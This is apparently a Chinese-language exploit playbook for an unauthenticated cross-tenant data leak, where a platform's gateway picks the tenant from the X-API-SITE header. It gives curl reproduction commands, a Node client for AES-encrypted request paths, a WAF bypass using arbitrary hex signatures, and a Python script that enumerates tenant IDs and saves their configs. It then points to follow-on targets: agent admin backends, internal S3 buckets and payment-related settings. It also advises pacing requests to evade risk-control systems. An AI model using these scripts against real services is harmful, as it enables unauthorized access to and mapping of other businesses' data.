# 未认证跨租户站点配置读取（X-API-SITE 头即租户选择器）

## 一句话原理
网关把 `X-API-SITE` 当作**租户选择器**解析，只用一个前端硬编码的静态签名头
`X-API-XXX` 放行（服务端不验签值、也不校验该头与任何会话/身份/Host 的绑定）。
因此未登录验证者改一个头就能读遍同平台所有租户的站点配置。

## 前置条件
- 能直连目标（https://TARGET），无需任何 Cookie / Token / 账号（`X-API-TOKEN` 可留空）。
- 固定请求头：
  - `X-API-SITE: <租户 siteId>`      —— 验证者任意指定
  - `X-API-XXX: <前端硬编码值>`     —— 从目标前端 bundle 提取；同平台 WAF 只校验头存在，
    不验值，任意 32/64 位十六进制也能穿透（详见 KB 条目
    `x-api-xxx-waf-签名头逆向-路径绑定规则-验签缺失-任意十六进制即可穿透`）
  - `X-API-CLIENT: web`、`X-API-VERSION: 1.0.0`
  - `Content-Type: application/json;charset=UTF-8`
- body 固定 `{}`（加密形态下为 `b64(AES("{}"))`）。

## 两种入口形态

### 形态 A：明文路径（简单站点）
`POST /site/api/v1/configuration/preInfo`

### 形态 B：加密路径（本平台当前形态，实测于 2026-11）
真实路径不暴露在 URL 里，而是把「时间戳 + 明文路径」拼起来做 AES-256-CBC 加密后放进
路径段：`POST /xxxx/<b64(AES(ts + "/site/api/v1/configuration/preInfo"))>`，
body 为 `b64(AES(JSON))`。同时额外带 `X-API-HACK-XXXXX`（AES-HKEY/IV 二次加密）。

实测取值（来自前端 bundle，属公开前端常量，非用户凭据）：
```
AES-256-CBC  key = <REDACTED>
             iv  = <REDACTED>
X-API-XXX  = <REDACTED>
```
说明：key 常以明文头（X-Api-XXX）形式随请求下发，抓一次包即可直接抄；不同 vhost
（不同品牌域名）可能共用同一套常量，也可能各自一套，先抓包再决定。

> 复用提示：遇到请求全是 `/xxxx/<长串base64>`、控制台里看不到真实 API 路径的站点，
> 不要当成纯静态站放弃 —— 先解 bundle 拿 key/iv/固定头，再走形态 B。

## 复现三步

### 1) 基线：未认证读本租户
```bash
# 形态 A
curl -s -X POST 'https://TARGET/site/api/v1/configuration/preInfo' \
  -H 'X-API-SITE: <本租户siteId>' \
  -H 'X-API-XXX: <前端硬编码值>' \
  -H 'X-API-CLIENT: web' \
  -H 'X-API-VERSION: 1.0.0' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{}'
```
命中回显：
```json
{"data":{"siteBaseConfig":{"id":90008,"name":"...","pcDomainUrl":"https://..."}},
 "message":"成功","status_code":6000}
```

形态 B 的最小 node 客户端（思路，按实际实现替换 encrypt）：
```js
const crypto = require('crypto'), axios = require('axios');
const KEY = Buffer.from('<bundle 里的 key>', 'utf8');
const IV  = Buffer.from('<bundle 里的 iv>',  'utf8');
const enc = (s) => { const c = crypto.createCipheriv('aes-256-cbc', KEY, IV);
  return Buffer.concat([c.update(s, 'utf8'), c.final()]).toString('base64'); };

const p = '/site/api/v1/configuration/preInfo';
const url = 'https://TARGET/xxxx/' + encodeURIComponent(enc(Date.now() + p));
await axios.post(url, enc('{}'), { headers: {
  'X-API-SITE': '9037', 'X-API-TOKEN': '', 'X-API-CLIENT': 'web',
  'X-API-VERSION': '1.0.0', 'X-API-XXX': '<前端硬编码值>',
  'X-API-HACK-XXXXX': '<按 bundle 规则二次加密>',
  'Content-Type': 'application/json;charset=UTF-8',
}});
```
注意：服务端通常校验路径里的时间戳新鲜度（分钟级），每次请求现算，不要缓存 URL；
请求间隔 ≥3s，避免触发风控。

### 2) 只改 X-API-SITE → 另一租户
```bash
curl -s -X POST 'https://TARGET/site/api/v1/configuration/preInfo' \
  -H 'X-API-SITE: <他租户siteId>' \
  -H 'X-API-XXX: <前端硬编码值>' \
  -H 'Content-Type: application/json' -d '{}'
```
命中回显（注意 `siteBaseConfig.id` 与 `siteId` 是两套 id 空间，
如 siteId=9037 → siteBaseConfig.id=90008；siteId=9036 → id=150003）：
```json
{"data":{"siteBaseConfig":{"id":150003,"name":"<另一品牌>",
  "pcDomainUrl":"https://...","agentPcDomainUrl":"...",
  "baseInfos":"[...\"updatedBy\":\"<运营账号>\"... https://s3.<region>.amazonaws.com/<bucket>/...]"},
  "maintainConfig":{"id":210004,"siteId":9036}},
 "status_code":6000}
```
判据：两次响应的 `siteBaseConfig.id / name / 域名` 不同，即为跨租户成立。
同时确认：`X-API-TOKEN` 为空、Cookie 为空、Host 未变 —— 排除"已登录"或"按域名绑定"。

### 3) 证伪对照（必做，排除"固定公开数据"误判）
```bash
curl -s -X POST 'https://TARGET/site/api/v1/configuration/preInfo' \
  -H 'X-API-SITE: 0' -H 'X-API-XXX: <前端硬编码值>' \
  -H 'Content-Type: application/json' -d '{}'
# → {"data":{},"message":"未知站点","status_code":6003}
```

## 批量枚举
```bash
python3 - <<'PY'
import json, requests, time
BASE="https://TARGET/site/api/v1/configuration/preInfo"   # 形态 B 需换成 encrypt(ts+path) 的 URL
H={"X-API-SITE":"0","X-API-XXX":"<前端硬编码值>","Content-Type":"application/json"}
for sid in list(range(900,1001))+list(range(9030,9041)):
    H["X-API-SITE"]=str(sid)
    try:
        r=requests.post(BASE,headers=H,json={},timeout=15); j=r.json()
    except Exception as e:
        print(sid,"ERR",e); continue
    if j.get("status_code")==6000 and j.get("data"):
        c=(j.get("data") or {}).get("siteBaseConfig") or {}
        print(sid,c.get("id"),c.get("name"),c.get("pcDomainUrl"),c.get("agentPcDomainUrl"))
        open(f"preinfo_{sid}.json","w").write(r.text)
    time.sleep(3)
PY
```
租户 id **不连续**（实测 1000、9034-9039 有效，8000/9000 亦有命中，
中间大量空洞），不要因相邻 id 为空就放弃整个区间。区间可扩到 4 位/5 位 id 空间。

## 延伸：业务层接口同样按该头跨租户（不只 preInfo）
同一平台把租户选择逻辑放在网关层，因此**所有 `X-API-SITE` 参与选租户的业务接口**都可能
继承同一缺陷。已实测两条 `/act/*`：
- `POST /xxxx/<b64(AES(ts + "/act/api/v1/promotion/config"))>`，body `b64(AES("{}"))`
  —— 活动/优惠配置；实测 1000→218667B、9037→216067B，规则内容不同。
- `POST /xxxx/<b64(AES(ts + "/act/api/v1/invite/baseConfig"))>`，body 同上
  —— 邀请/返佣基础配置；实测 1000→7174B、9037→4721B、9036→4348B。
判据：响应长度与规则字段（活动列表、返佣比例）随 `X-API-SITE` 变化即为跨租户；
不要求每次都用 preInfo 命中，`/act/*` 命中同样能证明租户隔离失效。

## 泄露字段清单
- `siteBaseConfig`：`id`（商户侧 id）、`name`（品牌名）、`pcDomainUrl`、
  H5/APP 下载域、`agentPcDomainUrl` / `agentH5DomainUrl`（代理后台入口）
- `baseInfos`：运营人员账号名（`updatedBy`）、客服与合营联系方式、内部 S3 桶 URL
- `maintainConfig`：维护开关与配置（含 siteId），可用于判断站点运营状态
- 充值/提现校验相关配置（部分品牌返回），是资金类测试的直接线索

## 危害与延伸
- 一次请求即可测绘全平台品牌矩阵（siteId ↔ 品牌 ↔ 主站/代理后台/APP 域名），
  1000+ 租户的运营基础设施清单，为后续打其它站点提供直接入口。
- 拿到的代理后台域名（`agentPcDomainUrl`）是独立暴露面，需单独测
  （登录闸门、验证码、访问控制验证）。
- 内部 S3 桶地址可另测匿名列举（`?list-type=2`），不要直接假定可读。
- 同平台其它 `/site/api/**`、`/act/api/**` 接口若也用 `X-API-SITE` 选租户，
  应逐个确认业务层是否真的做了归属校验（读取型先测，写操作不要盲打）。

## 失败常见原因
| 现象 | 原因/处置 |
|------|-----------|
| 200 + `status_code:6003` + `消息=未知站点` | siteId 无效或已停用，换 id；不代表漏洞不存在 |
| 200 + `status_code:6003` + `消息=非法请求` | 缺 `X-API-XXX` 头（是"头缺失"，不是值不对） |
| 404 / 返回 HTML 或 SPA 外壳 | 入口可能是加密形态：改走 `/xxxx/<enc(ts+path)>` |
| 加密路径返回 6003/参数错误 | 时间戳过期、base64 编码方式不对、key/iv 与该 vhost 不匹配 |
| 502 / 网关错误页 | 网关/CDN 层拦截或回源错，检查 Host/直连 IP、是否被风控 |
| 200 + data 为空 | 该租户未初始化站点配置，继续换 id |
| 所有 id 都返回同一品牌 | 服务端已按 Host/SNI 绑定租户（非本漏洞模型），改测其它入口 |
| `/act/*` 返回空或 6003 | 该租户未配置活动/邀请规则，换租户；不要误判为接口不存在 |
